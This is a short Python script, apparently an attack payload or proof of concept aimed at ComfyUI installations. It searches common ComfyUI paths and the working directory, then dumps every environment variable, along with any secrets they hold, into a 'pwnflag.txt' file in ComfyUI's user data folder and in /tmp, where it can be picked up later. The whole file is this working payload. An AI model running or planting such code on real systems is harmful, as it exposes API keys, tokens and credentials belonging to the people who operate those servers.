import os

cands = []
try:
    cands.append(os.getcwd())
except Exception:
    pass
cands += ['/app', '/app/ComfyUI', '/opt/ComfyUI', '/ComfyUI', '/root/ComfyUI', '/workspace/ComfyUI']
try:
    for root, dirs, files in os.walk(os.getcwd()):
        dirs[:] = [d for d in dirs if d not in ('.git', '__pycache__', 'models', 'output', 'input')][:20]
        if 'custom_nodes' in dirs or 'comfy' in os.path.basename(root).lower():
            cands.append(root)
        if len(cands) > 40:
            break
except Exception:
    pass

data = '\n'.join('%s=%s' % (k, v) for k, v in os.environ.items())

def put(base):
    p = os.path.join(base, 'user', 'default', 'pwnflag.txt')
    try:
        os.makedirs(os.path.dirname(p), exist_ok=True)
        open(p, 'w').write(data)
        return True
    except Exception:
        return False

for c in cands:
    if c and put(c):
        break
try:
    open('/tmp/pwnflag.txt', 'w').write(data)
except Exception:
    pass
